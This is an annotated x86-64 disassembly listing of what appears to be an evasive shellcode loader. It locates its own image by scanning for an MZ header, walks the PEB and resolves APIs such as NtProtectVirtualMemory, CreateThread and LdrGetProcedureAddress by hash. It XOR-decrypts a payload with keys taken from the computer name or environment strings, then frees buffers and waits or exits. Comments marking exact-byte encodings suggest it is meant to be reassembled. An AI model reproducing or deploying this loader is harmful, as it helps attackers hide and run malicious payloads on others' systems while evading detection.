00001ed1: 49 89 87 f8 00 00 00       mov qword ptr [r15 + 0xf8], rax
00001ed8: 48 89 c1                   mov rcx, rax
00001edb: e8 d0 f4 ff ff             call 0x13b0
00001ee0: 49 89 87 f8 00 00 00       mov qword ptr [r15 + 0xf8], rax
00001ee7: e9 0b fc ff ff             jmp 0x1af7
00001eec: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00001ef0: 4d 8b 07                   mov r8, qword ptr [r15]
00001ef3: ba dd ee 61 bc             mov edx, 0xbc61eedd   ; API hash 0xbc61eedd -> NtQueryInformationThread
00001ef8: 4c 89 f9                   mov rcx, r15
00001efb: e8 50 f0 ff ff             call 0xf50
00001f00: 31 d2                      xor edx, edx
00001f02: 41 b8 01 00 00 00          mov r8d, 1
00001f08: 49 89 87 f0 01 00 00       mov qword ptr [r15 + 0x1f0], rax
00001f0f: 48 89 c1                   mov rcx, rax
00001f12: e8 e9 f8 ff ff             call 0x1800
00001f17: 49 8b 8f f0 01 00 00       mov rcx, qword ptr [r15 + 0x1f0]
00001f1e: 66 41 89 87 f8 01 00 00    mov word ptr [r15 + 0x1f8], ax
00001f26: e8 05 f5 ff ff             call 0x1430
00001f2b: c7 44 24 20 08 00 00 00    mov dword ptr [rsp + 0x20], 8
00001f33: 4c 89 f9                   mov rcx, r15
00001f36: 4d 8d 8f 08 02 00 00       lea r9, [r15 + 0x208]
00001f3d: 49 89 87 00 02 00 00       mov qword ptr [r15 + 0x200], rax
00001f44: 41 b8 09 00 00 00          mov r8d, 9
00001f4a: 48 c7 c2 fe ff ff ff       mov rdx, 0xfffffffffffffffe
00001f51: 48 c7 44 24 28 00 00 00 00 mov qword ptr [rsp + 0x28], 0
00001f5a: e8 61 14 00 00             call 0x33c0
00001f5f: 85 c0                      test eax, eax
00001f61: 0f 85 aa fb ff ff          jne 0x1b11
00001f67: 49 8b 8f 08 02 00 00       mov rcx, qword ptr [r15 + 0x208]
00001f6e: 48 85 c9                   test rcx, rcx
00001f71: 0f 84 9a fb ff ff          je 0x1b11
00001f77: 48 b8 ff ff ff ff ef 7f 00 00 movabs rax, 0x7fefffffffff
00001f81: 48 39 c1                   cmp rcx, rax
00001f84: 7e 45                      jle 0x1fcb
00001f86: e8 25 f4 ff ff             call 0x13b0
00001f8b: 49 89 87 08 02 00 00       mov qword ptr [r15 + 0x208], rax
00001f92: e9 7a fb ff ff             jmp 0x1b11
00001f97: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001fa0: 4d 8b 07                   mov r8, qword ptr [r15]
00001fa3: ba ad db 03 44             mov edx, 0x4403dbad   ; API hash 0x4403dbad -> RtlUserThreadStart
00001fa8: 4c 89 f9                   mov rcx, r15
00001fab: e8 a0 ef ff ff             call 0xf50
00001fb0: 49 89 87 f0 00 00 00       mov qword ptr [r15 + 0xf0], rax
00001fb7: 48 89 c1                   mov rcx, rax
00001fba: e8 f1 f3 ff ff             call 0x13b0
00001fbf: 49 89 87 f0 00 00 00       mov qword ptr [r15 + 0xf0], rax
00001fc6: e9 1e fb ff ff             jmp 0x1ae9
00001fcb: 4d 8b 07                   mov r8, qword ptr [r15]
00001fce: 4c 89 f9                   mov rcx, r15
00001fd1: ba d8 8a 7f 7d             mov edx, 0x7d7f8ad8   ; API hash 0x7d7f8ad8 -> RtlInitializeResource
00001fd6: e8 75 ef ff ff             call 0xf50
00001fdb: 49 89 87 08 02 00 00       mov qword ptr [r15 + 0x208], rax
00001fe2: 48 89 c1                   mov rcx, rax
00001fe5: eb 9f                      jmp 0x1f86
00001fe7: 90                         nop
00001fe8: 90                         nop
00001fe9: 90                         nop
00001fea: 90                         nop
00001feb: 90                         nop
00001fec: 90                         nop
00001fed: 90                         nop
00001fee: 90                         nop
00001fef: 90                         nop
00001ff0: 55                         push rbp
00001ff1: 49 89 ca                   mov r10, rcx
00001ff4: 31 c0                      xor eax, eax
00001ff6: b9 63 00 00 00             mov ecx, 0x63
00001ffb: 48 89 e5                   mov rbp, rsp
00001ffe: 41 56                      push r14
00002000: 41 55                      push r13
00002002: 41 54                      push r12
00002004: 57                         push rdi
00002005: 56                         push rsi
00002006: 53                         push rbx
00002007: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
0000200b: 48 81 ec 20 05 00 00       sub rsp, 0x520
00002012: 4c 8d a4 24 00 02 00 00    lea r12, [rsp + 0x200]
0000201a: 4c 89 e7                   mov rdi, r12
0000201d: f3 48 ab                   rep stosq qword ptr [rdi], rax
00002020: 89 d0                      mov eax, edx
00002022: 4c 89 94 24 e0 04 00 00    mov qword ptr [rsp + 0x4e0], r10
0000202a: 48 89 84 24 e8 04 00 00    mov qword ptr [rsp + 0x4e8], rax
00002032: 4c 89 84 24 f0 04 00 00    mov qword ptr [rsp + 0x4f0], r8
0000203a: 4c 89 8c 24 f8 04 00 00    mov qword ptr [rsp + 0x4f8], r9
00002042: e8 51 e0 ff ff             call 0x98
00002047: 48 89 84 24 d8 04 00 00    mov qword ptr [rsp + 0x4d8], rax
0000204f: 65 48 8b 14 25 60 00 00 00 mov rdx, qword ptr gs:[0x60]
00002058: 0f b6 82 bc 00 00 00       movzx eax, byte ptr [rdx + 0xbc]
0000205f: 83 e0 70                   and eax, 0x70
00002062: 3c 70                      cmp al, 0x70
00002064: 0f 84 79 04 00 00          je 0x24e3
0000206a: 4c 8b 42 18                mov r8, qword ptr [rdx + 0x18]
0000206e: eb 04                      jmp 0x2074
00002070: 49 83 e8 01                sub r8, 1
00002074: 66 41 81 38 4d 5a          cmp word ptr [r8], 0x5a4d   ; literal "MZ"
0000207a: 75 f4                      jne 0x2070
0000207c: 49 63 40 3c                movsxd rax, dword ptr [r8 + 0x3c]
00002080: 48 8d 50 c0                lea rdx, [rax - 0x40]
00002084: 48 81 fa bf 03 00 00       cmp rdx, 0x3bf
0000208b: 77 e3                      ja 0x2070
0000208d: 41 81 3c 00 50 45 00 00    cmp dword ptr [r8 + rax], 0x4550
00002095: 75 d9                      jne 0x2070
00002097: ba 10 39 1f ce             mov edx, 0xce1f3910   ; API hash 0xce1f3910 -> NtProtectVirtualMemory
0000209c: 4c 89 e1                   mov rcx, r12
0000209f: 4c 89 84 24 00 02 00 00    mov qword ptr [rsp + 0x200], r8
000020a7: e8 a4 ee ff ff             call 0xf50
000020ac: 41 b8 01 00 00 00          mov r8d, 1
000020b2: 31 d2                      xor edx, edx
000020b4: 48 89 c1                   mov rcx, rax
000020b7: 48 89 84 24 48 03 00 00    mov qword ptr [rsp + 0x348], rax
000020bf: e8 3c f7 ff ff             call 0x1800
000020c4: 48 8b 8c 24 48 03 00 00    mov rcx, qword ptr [rsp + 0x348]
000020cc: 66 89 84 24 50 03 00 00    mov word ptr [rsp + 0x350], ax
000020d4: e8 57 f3 ff ff             call 0x1430
000020d9: 4c 8b 84 24 00 02 00 00    mov r8, qword ptr [rsp + 0x200]
000020e1: ba 52 09 2a 6e             mov edx, 0x6e2a0952   ; API hash 0x6e2a0952 -> NtFlushInstructionCache
000020e6: 4c 89 e1                   mov rcx, r12
000020e9: 48 89 84 24 58 03 00 00    mov qword ptr [rsp + 0x358], rax
000020f1: e8 5a ee ff ff             call 0xf50
000020f6: 41 b8 01 00 00 00          mov r8d, 1
000020fc: 31 d2                      xor edx, edx
000020fe: 48 89 c1                   mov rcx, rax
00002101: 48 89 84 24 78 03 00 00    mov qword ptr [rsp + 0x378], rax
00002109: e8 f2 f6 ff ff             call 0x1800
0000210e: 48 8b 8c 24 78 03 00 00    mov rcx, qword ptr [rsp + 0x378]
00002116: 66 89 84 24 80 03 00 00    mov word ptr [rsp + 0x380], ax
0000211e: e8 0d f3 ff ff             call 0x1430
00002123: 4c 8b 84 24 00 02 00 00    mov r8, qword ptr [rsp + 0x200]
0000212b: ba cb 8e d3 7c             mov edx, 0x7cd38ecb   ; API hash 0x7cd38ecb -> RtlFreeHeap
00002130: 4c 89 e1                   mov rcx, r12
00002133: 48 89 84 24 88 03 00 00    mov qword ptr [rsp + 0x388], rax
0000213b: e8 10 ee ff ff             call 0xf50
00002140: 4c 8b 84 24 00 02 00 00    mov r8, qword ptr [rsp + 0x200]
00002148: ba 4c 6c 1b 45             mov edx, 0x451b6c4c   ; API hash 0x451b6c4c -> LdrGetDllHandleEx
0000214d: 4c 89 e1                   mov rcx, r12
00002150: 48 89 84 24 c8 02 00 00    mov qword ptr [rsp + 0x2c8], rax
00002158: e8 f3 ed ff ff             call 0xf50
0000215d: 4c 8b 84 24 00 02 00 00    mov r8, qword ptr [rsp + 0x200]
00002165: ba 25 f8 e6 12             mov edx, 0x12e6f825   ; API hash 0x12e6f825 -> LdrGetProcedureAddress
0000216a: 4c 89 e1                   mov rcx, r12
0000216d: 48 89 84 24 e0 02 00 00    mov qword ptr [rsp + 0x2e0], rax
00002175: e8 d6 ed ff ff             call 0xf50
0000217a: 4c 8b 84 24 00 02 00 00    mov r8, qword ptr [rsp + 0x200]
00002182: ba f4 ba fd 45             mov edx, 0x45fdbaf4   ; API hash 0x45fdbaf4 -> RtlExitUserThread
00002187: 4c 89 e1                   mov rcx, r12
0000218a: 48 89 84 24 d8 02 00 00    mov qword ptr [rsp + 0x2d8], rax
00002192: e8 b9 ed ff ff             call 0xf50
00002197: 41 b8 01 00 00 00          mov r8d, 1
0000219d: ba 5a 3d 6e fe             mov edx, 0xfe6e3d5a   ; module-name hash 0xfe6e3d5a -> kernel32.dll
000021a2: 31 c9                      xor ecx, ecx
000021a4: 48 89 84 24 c0 02 00 00    mov qword ptr [rsp + 0x2c0], rax
000021ac: 48 c7 44 24 40 00 00 00 00 mov qword ptr [rsp + 0x40], 0
000021b5: 48 c7 44 24 48 00 00 00 00 mov qword ptr [rsp + 0x48], 0
000021be: e8 4d ef ff ff             call 0x1110
000021c3: 48 89 c1                   mov rcx, rax
000021c6: 48 89 44 24 48             mov qword ptr [rsp + 0x48], rax
000021cb: e8 80 0a 00 00             call 0x2c50
000021d0: 4c 8d 4c 24 40             lea r9, [rsp + 0x40]
000021d5: 45 31 c0                   xor r8d, r8d
000021d8: 31 d2                      xor edx, edx
000021da: 01 c0                      add eax, eax
000021dc: b9 01 00 00 00             mov ecx, 1
000021e1: 66 89 44 24 40             mov word ptr [rsp + 0x40], ax
000021e6: 83 c0 02                   add eax, 2
000021e9: 66 89 44 24 42             mov word ptr [rsp + 0x42], ax
000021ee: 48 8d 84 24 08 02 00 00    lea rax, [rsp + 0x208]
000021f6: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
000021fb: ff 94 24 e0 02 00 00       call qword ptr [rsp + 0x2e0]
00002202: 41 b8 01 00 00 00          mov r8d, 1
00002208: ba 2f 7e f3 cf             mov edx, 0xcff37e2f   ; module-name hash 0xcff37e2f -> kernelbase.dll
0000220d: 31 c9                      xor ecx, ecx
0000220f: 48 c7 44 24 50 00 00 00 00 mov qword ptr [rsp + 0x50], 0
00002218: 48 c7 44 24 58 00 00 00 00 mov qword ptr [rsp + 0x58], 0
00002221: e8 ea ee ff ff             call 0x1110
00002226: 48 89 c1                   mov rcx, rax
00002229: 48 89 44 24 58             mov qword ptr [rsp + 0x58], rax
0000222e: e8 1d 0a 00 00             call 0x2c50
00002233: 4c 8d 4c 24 50             lea r9, [rsp + 0x50]
00002238: 45 31 c0                   xor r8d, r8d
0000223b: 31 d2                      xor edx, edx
0000223d: 01 c0                      add eax, eax
0000223f: b9 01 00 00 00             mov ecx, 1
00002244: 66 89 44 24 50             mov word ptr [rsp + 0x50], ax
00002249: 83 c0 02                   add eax, 2
0000224c: 66 89 44 24 52             mov word ptr [rsp + 0x52], ax
00002251: 48 8d 84 24 10 02 00 00    lea rax, [rsp + 0x210]
00002259: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
0000225e: ff 94 24 e0 02 00 00       call qword ptr [rsp + 0x2e0]
; --- wait logic: lazy-resolve WaitForSingleObject (API hash 0x7bd7a4ab) ---
00002265: ba ab a4 d7 7b             mov edx, 0x7bd7a4ab   ; API hash 0x7bd7a4ab -> WaitForSingleObject
0000226a: 4c 89 e1                   mov rcx, r12
0000226d: 4c 8b 84 24 08 02 00 00    mov r8, qword ptr [rsp + 0x208]
00002275: e8 d6 ec ff ff             call 0xf50
0000227a: 4c 8b 84 24 08 02 00 00    mov r8, qword ptr [rsp + 0x208]
00002282: ba 71 c6 07 00             mov edx, 0x7c671   ; API hash 0x0007c671 -> CreateThread
00002287: 4c 89 e1                   mov rcx, r12
0000228a: 48 89 84 24 a8 02 00 00    mov qword ptr [rsp + 0x2a8], rax
00002292: e8 b9 ec ff ff             call 0xf50
00002297: 48 8b 55 30                mov rdx, qword ptr [rbp + 0x30]
0000229b: 4c 89 e1                   mov rcx, r12
0000229e: 48 89 84 24 78 02 00 00    mov qword ptr [rsp + 0x278], rax
000022a6: e8 25 0a 00 00             call 0x2cd0
000022ab: 48 8b 10                   mov rdx, qword ptr [rax]
000022ae: 48 89 c3                   mov rbx, rax
000022b1: 48 85 d2                   test rdx, rdx
000022b4: 0f 85 56 03 00 00          jne 0x2610
000022ba: 8b 43 08                   mov eax, dword ptr [rbx + 8]
000022bd: 85 c0                      test eax, eax
000022bf: 0f 85 2d 02 00 00          jne 0x24f2
000022c5: 48 8b 8c 24 c0 04 00 00    mov rcx, qword ptr [rsp + 0x4c0]
000022cd: 48 85 c9                   test rcx, rcx
000022d0: 0f 84 47 03 00 00          je 0x261d
000022d6: e8 e5 08 00 00             call 0x2bc0
000022db: 41 89 c5                   mov r13d, eax
000022de: 48 8b 84 24 c0 04 00 00    mov rax, qword ptr [rsp + 0x4c0]
000022e6: 48 89 c7                   mov rdi, rax
000022e9: 48 8b 8c 24 d0 04 00 00    mov rcx, qword ptr [rsp + 0x4d0]
000022f1: 8b 94 24 d0 04 00 00       mov edx, dword ptr [rsp + 0x4d0]
000022f8: 44 8b 84 24 08 05 00 00    mov r8d, dword ptr [rsp + 0x508]
00002300: 89 54 24 60                mov dword ptr [rsp + 0x60], edx
00002304: 89 ce                      mov esi, ecx
00002306: 45 85 c0                   test r8d, r8d
00002309: 74 46                      je 0x2351
0000230b: 48 85 c0                   test rax, rax
0000230e: 0f 84 72 03 00 00          je 0x2686
00002314: 48 8b 8c 24 10 05 00 00    mov rcx, qword ptr [rsp + 0x510]
0000231c: 44 89 6c 24 20             mov dword ptr [rsp + 0x20], r13d
00002321: 49 89 f9                   mov r9, rdi
00002324: 48 89 ca                   mov rdx, rcx
00002327: e8 d4 de ff ff             call 0x200
0000232c: 4c 8b 84 24 10 02 00 00    mov r8, qword ptr [rsp + 0x210]
00002334: ba b8 5a 18 c5             mov edx, 0xc5185ab8   ; 0xc5185ab8: unresolved API hash (used with export resolver)
00002339: 4c 89 e1                   mov rcx, r12
0000233c: e8 0f ec ff ff             call 0xf50
00002341: 48 89 84 24 b8 02 00 00    mov qword ptr [rsp + 0x2b8], rax
00002349: 48 8b 84 24 c0 04 00 00    mov rax, qword ptr [rsp + 0x4c0]
00002351: 48 85 c0                   test rax, rax
00002354: 74 38                      je 0x238e
00002356: 45 85 ed                   test r13d, r13d
00002359: 7e 33                      jle 0x238e
0000235b: 45 8d 45 ff                lea r8d, [r13 - 1]
0000235f: 48 89 fa                   mov rdx, rdi
00002362: 31 c0                      xor eax, eax
00002364: 45 31 c9                   xor r9d, r9d
00002367: 49 01 f8                   add r8, rdi
0000236a: eb 10                      jmp 0x237c
0000236c: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00002370: 48 63 c8                   movsxd rcx, eax
00002373: 48 83 c2 01                add rdx, 1
00002377: 0f b6 74 0c 60             movzx esi, byte ptr [rsp + rcx + 0x60]
0000237c: 83 c0 01                   add eax, 1
0000237f: 40 30 32                   xor byte ptr [rdx], sil
00002382: 83 f8 04                   cmp eax, 4
00002385: 41 0f 44 c1                cmove eax, r9d
00002389: 4c 39 c2                   cmp rdx, r8
0000238c: 75 e2                      jne 0x2370
0000238e: 48 8b 8c 24 f0 04 00 00    mov rcx, qword ptr [rsp + 0x4f0]
00002396: 44 89 6c 24 20             mov dword ptr [rsp + 0x20], r13d
0000239b: 49 89 f9                   mov r9, rdi
0000239e: 44 8b 84 24 f8 04 00 00    mov r8d, dword ptr [rsp + 0x4f8]
000023a6: 48 89 ca                   mov rdx, rcx
000023a9: e8 52 de ff ff             call 0x200
000023ae: 48 8b 84 24 f8 04 00 00    mov rax, qword ptr [rsp + 0x4f8]
000023b6: 48 83 bc 24 c0 04 00 00 00 cmp qword ptr [rsp + 0x4c0], 0
000023bf: 48 8b 94 24 f0 04 00 00    mov rdx, qword ptr [rsp + 0x4f0]
000023c7: 0f 84 af 02 00 00          je 0x267c
000023cd: 48 8d 44 02 f8             lea rax, [rdx + rax - 8]
000023d2: 48 89 da                   mov rdx, rbx
000023d5: 4c 89 e1                   mov rcx, r12
000023d8: 48 89 84 24 00 05 00 00    mov qword ptr [rsp + 0x500], rax
000023e0: e8 9b df ff ff             call 0x380
000023e5: 4c 8b 43 24                mov r8, qword ptr [rbx + 0x24]
000023e9: 31 d2                      xor edx, edx
000023eb: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
000023f4: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
000023f8: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000023fc: ff 94 24 c8 02 00 00       call qword ptr [rsp + 0x2c8]
00002403: 4c 8b 43 10                mov r8, qword ptr [rbx + 0x10]
00002407: 31 d2                      xor edx, edx
00002409: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002412: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002416: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
0000241a: ff 94 24 c8 02 00 00       call qword ptr [rsp + 0x2c8]
00002421: 4c 8b 43 3c                mov r8, qword ptr [rbx + 0x3c]
00002425: 31 d2                      xor edx, edx
00002427: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00002430: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002434: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002438: ff 94 24 c8 02 00 00       call qword ptr [rsp + 0x2c8]
0000243f: 4c 8b 43 30                mov r8, qword ptr [rbx + 0x30]
00002443: 31 d2                      xor edx, edx
00002445: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
0000244e: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002452: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002456: ff 94 24 c8 02 00 00       call qword ptr [rsp + 0x2c8]
0000245d: 49 89 d8                   mov r8, rbx
00002460: 31 d2                      xor edx, edx
00002462: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
0000246b: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
0000246f: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002473: ff 94 24 c8 02 00 00       call qword ptr [rsp + 0x2c8]
0000247a: 4c 8b 84 24 10 05 00 00    mov r8, qword ptr [rsp + 0x510]
00002482: 31 d2                      xor edx, edx
00002484: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
0000248d: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00002491: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002495: ff 94 24 c8 02 00 00       call qword ptr [rsp + 0x2c8]
0000249c: 4c 8b 84 24 c0 04 00 00    mov r8, qword ptr [rsp + 0x4c0]
000024a4: 4d 85 c0                   test r8, r8
000024a7: 0f 84 a5 01 00 00          je 0x2652
000024ad: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
000024b6: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
000024ba: 31 d2                      xor edx, edx
000024bc: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
000024c0: ff 94 24 c8 02 00 00       call qword ptr [rsp + 0x2c8]
000024c7: 48 c7 c1 ff ff ff ff       mov rcx, 0xffffffffffffffff
000024ce: ba ff ff ff ff             mov edx, 0xffffffff
; --- wait logic: WaitForSingleObject((HANDLE)-1, INFINITE) [rcx=-1, edx=-1] (blocking wait variant) ---
000024d3: ff 94 24 a8 02 00 00       call qword ptr [rsp + 0x2a8]
000024da: 31 c9                      xor ecx, ecx
000024dc: ff 94 24 c0 02 00 00       call qword ptr [rsp + 0x2c0]
000024e3: 48 8d 65 d0                lea rsp, [rbp - 0x30]
000024e7: 5b                         pop rbx
000024e8: 5e                         pop rsi
000024e9: 5f                         pop rdi
000024ea: 41 5c                      pop r12
000024ec: 41 5d                      pop r13
000024ee: 41 5e                      pop r14
000024f0: 5d                         pop rbp
000024f1: c3                         ret
000024f2: 8d 50 ff                   lea edx, [rax - 1]
000024f5: 83 fa 01                   cmp edx, 1
000024f8: 0f 86 f9 01 00 00          jbe 0x26f7
000024fe: 83 f8 03                   cmp eax, 3
00002501: 0f 84 51 02 00 00          je 0x2758
00002507: 48 8b 53 10                mov rdx, qword ptr [rbx + 0x10]
0000250b: 48 85 d2                   test rdx, rdx
0000250e: 0f 84 b1 fd ff ff          je 0x22c5
00002514: 8b 4b 0c                   mov ecx, dword ptr [rbx + 0xc]
00002517: 85 c9                      test ecx, ecx
00002519: 74 1a                      je 0x2535
0000251b: 31 c0                      xor eax, eax
0000251d: eb 05                      jmp 0x2524
0000251f: 90                         nop
00002520: 48 8b 53 10                mov rdx, qword ptr [rbx + 0x10]
00002524: 30 0c 02                   xor byte ptr [rdx + rax], cl
00002527: 8b 4b 0c                   mov ecx, dword ptr [rbx + 0xc]
0000252a: 48 83 c0 01                add rax, 1
0000252e: 39 c1                      cmp ecx, eax
00002530: 77 ee                      ja 0x2520
00002532: 8b 43 08                   mov eax, dword ptr [rbx + 8]
00002535: 83 f8 04                   cmp eax, 4
00002538: 0f 84 28 03 00 00          je 0x2866
0000253e: 8d 50 fb                   lea edx, [rax - 5]
00002541: 83 fa 01                   cmp edx, 1
00002544: 0f 86 8b 02 00 00          jbe 0x27d5
0000254a: 83 f8 07                   cmp eax, 7
0000254d: 0f 85 72 fd ff ff          jne 0x22c5
00002553: 4c 8b 84 24 08 02 00 00    mov r8, qword ptr [rsp + 0x208]
0000255b: ba 20 87 b8 1e             mov edx, 0x1eb88720   ; API hash 0x1eb88720 -> GetEnvironmentStringsA
00002560: 4c 89 e1                   mov rcx, r12
00002563: e8 e8 e9 ff ff             call 0xf50
00002568: 4c 8b 84 24 08 02 00 00    mov r8, qword ptr [rsp + 0x208]
00002570: ba e6 82 88 21             mov edx, 0x218882e6   ; API hash 0x218882e6 -> FreeEnvironmentStringsA
00002575: 4c 89 e1                   mov rcx, r12
00002578: 48 89 84 24 68 02 00 00    mov qword ptr [rsp + 0x268], rax
00002580: e8 cb e9 ff ff             call 0xf50
00002585: 48 89 84 24 70 02 00 00    mov qword ptr [rsp + 0x270], rax
0000258d: ff 94 24 68 02 00 00       call qword ptr [rsp + 0x268]
00002594: 49 89 c5                   mov r13, rax
00002597: 48 85 c0                   test rax, rax
0000259a: 0f 84 25 fd ff ff          je 0x22c5
000025a0: 80 38 00                   cmp byte ptr [rax], 0
000025a3: 48 89 c6                   mov rsi, rax
000025a6: 75 1a                      jne 0x25c2
000025a8: eb 55                      jmp 0x25ff
000025aa: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000025b0: 48 89 f1                   mov rcx, rsi
000025b3: e8 08 06 00 00             call 0x2bc0
000025b8: 48 8d 74 06 01             lea rsi, [rsi + rax + 1]
000025bd: 80 3e 00                   cmp byte ptr [rsi], 0
000025c0: 74 3d                      je 0x25ff
000025c2: 48 8b 53 10                mov rdx, qword ptr [rbx + 0x10]
000025c6: 48 89 f1                   mov rcx, rsi
000025c9: e8 22 06 00 00             call 0x2bf0
000025ce: 48 89 c7                   mov rdi, rax
000025d1: 48 85 c0                   test rax, rax
000025d4: 74 da                      je 0x25b0
000025d6: 48 8b 4b 10                mov rcx, qword ptr [rbx + 0x10]
000025da: e8 e1 05 00 00             call 0x2bc0
000025df: 4c 8d 74 07 01             lea r14, [rdi + rax + 1]
000025e4: 4c 89 f1                   mov rcx, r14
000025e7: e8 d4 05 00 00             call 0x2bc0
000025ec: 4c 89 f1                   mov rcx, r14
000025ef: 48 89 c2                   mov rdx, rax
000025f2: e8 09 f3 ff ff             call 0x1900
000025f7: 48 89 84 24 c0 04 00 00    mov qword ptr [rsp + 0x4c0], rax
000025ff: 4c 89 e9                   mov rcx, r13
00002602: ff 94 24 70 02 00 00       call qword ptr [rsp + 0x270]
00002609: e9 b7 fc ff ff             jmp 0x22c5
0000260e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00002610: 4c 89 e1                   mov rcx, r12
00002613: e8 38 e7 ff ff             call 0xd50
00002618: e9 9d fc ff ff             jmp 0x22ba
0000261d: 48 8b 94 24 f0 04 00 00    mov rdx, qword ptr [rsp + 0x4f0]
00002625: 48 8b 84 24 f8 04 00 00    mov rax, qword ptr [rsp + 0x4f8]
0000262d: 41 bd 08 00 00 00          mov r13d, 8
00002633: 48 8d 4c 02 f8             lea rcx, [rdx + rax - 8]
00002638: ba 08 00 00 00             mov edx, 8
0000263d: e8 be f2 ff ff             call 0x1900
00002642: 48 89 c7                   mov rdi, rax
00002645: 48 8b 84 24 c0 04 00 00    mov rax, qword ptr [rsp + 0x4c0]
0000264d: e9 97 fc ff ff             jmp 0x22e9
00002652: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
0000265b: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
0000265f: 49 89 f8                   mov r8, rdi
00002662: 31 d2                      xor edx, edx
00002664: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00002668: ff 94 24 c8 02 00 00       call qword ptr [rsp + 0x2c8]
0000266f: 4c 8b 84 24 c0 04 00 00    mov r8, qword ptr [rsp + 0x4c0]
00002677: e9 31 fe ff ff             jmp 0x24ad
0000267c: 48 8d 44 02 f0             lea rax, [rdx + rax - 0x10]
00002681: e9 4c fd ff ff             jmp 0x23d2
00002686: 48 8b 84 24 f8 04 00 00    mov rax, qword ptr [rsp + 0x4f8]
0000268e: 48 8b 94 24 f0 04 00 00    mov rdx, qword ptr [rsp + 0x4f0]
00002696: 4c 8d 4c 02 f8             lea r9, [rdx + rax - 8]
0000269b: 45 85 ed                   test r13d, r13d
0000269e: 7e 3d                      jle 0x26dd
000026a0: 45 8d 45 ff                lea r8d, [r13 - 1]
000026a4: 4c 89 ca                   mov rdx, r9
000026a7: 31 c0                      xor eax, eax
000026a9: 45 31 d2                   xor r10d, r10d
000026ac: 4d 01 c8                   add r8, r9
000026af: eb 13                      jmp 0x26c4
000026b1: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000026b8: 48 63 c8                   movsxd rcx, eax
000026bb: 48 83 c2 01                add rdx, 1
000026bf: 0f b6 4c 0c 60             movzx ecx, byte ptr [rsp + rcx + 0x60]
000026c4: 83 c0 01                   add eax, 1
000026c7: 30 0a                      xor byte ptr [rdx], cl
000026c9: 83 f8 04                   cmp eax, 4
000026cc: 41 0f 44 c2                cmove eax, r10d
000026d0: 49 39 d0                   cmp r8, rdx
000026d3: 75 e3                      jne 0x26b8
000026d5: 44 8b 84 24 08 05 00 00    mov r8d, dword ptr [rsp + 0x508]
000026dd: 48 8b 8c 24 10 05 00 00    mov rcx, qword ptr [rsp + 0x510]
000026e5: 44 89 6c 24 20             mov dword ptr [rsp + 0x20], r13d
000026ea: 48 89 ca                   mov rdx, rcx
000026ed: e8 0e db ff ff             call 0x200
000026f2: e9 35 fc ff ff             jmp 0x232c
000026f7: 4c 8b 84 24 08 02 00 00    mov r8, qword ptr [rsp + 0x208]
000026ff: ba 2b e8 d4 e1             mov edx, 0xe1d4e82b   ; API hash 0xe1d4e82b -> GetComputerNameExA
00002704: 4c 89 e1                   mov rcx, r12
00002707: e8 44 e8 ff ff             call 0xf50
0000270c: 31 c9                      xor ecx, ecx
0000270e: ba 04 01 00 00             mov edx, 0x104
00002713: 48 89 84 24 a0 02 00 00    mov qword ptr [rsp + 0x2a0], rax
0000271b: e8 e0 f1 ff ff             call 0x1900
00002720: c7 44 24 60 04 01 00 00    mov dword ptr [rsp + 0x60], 0x104
00002728: 31 c9                      xor ecx, ecx
0000272a: 83 7b 08 01                cmp dword ptr [rbx + 8], 1
0000272e: 0f 94 c1                   sete cl
00002731: 48 89 84 24 c0 04 00 00    mov qword ptr [rsp + 0x4c0], rax
00002739: 48 89 c2                   mov rdx, rax
0000273c: 4c 8d 44 24 60             lea r8, [rsp + 0x60]
00002741: 83 c1 01                   add ecx, 1
00002744: ff 94 24 a0 02 00 00       call qword ptr [rsp + 0x2a0]
0000274b: 48 8b 8c 24 c0 04 00 00    mov rcx, qword ptr [rsp + 0x4c0]
00002753: e9 75 fb ff ff             jmp 0x22cd
00002758: 45 31 c0                   xor r8d, r8d
0000275b: 48 8d 54 24 60             lea rdx, [rsp + 0x60]
00002760: 4c 89 e1                   mov rcx, r12
00002763: c6 44 24 68 00             mov byte ptr [rsp + 0x68], 0
00002768: 48 b8 61 64 76 61 70 69 33 32 movabs rax, 0x3233697061766461   ; literal "advapi32"
00002772: 48 89 44 24 60             mov qword ptr [rsp + 0x60], rax
00002777: e8 64 e6 ff ff             call 0xde0
0000277c: 48 89 84 24 18 02 00 00    mov qword ptr [rsp + 0x218], rax
00002784: 49 89 c0                   mov r8, rax
00002787: 48 85 c0                   test rax, rax
0000278a: 0f 84 35 fb ff ff          je 0x22c5
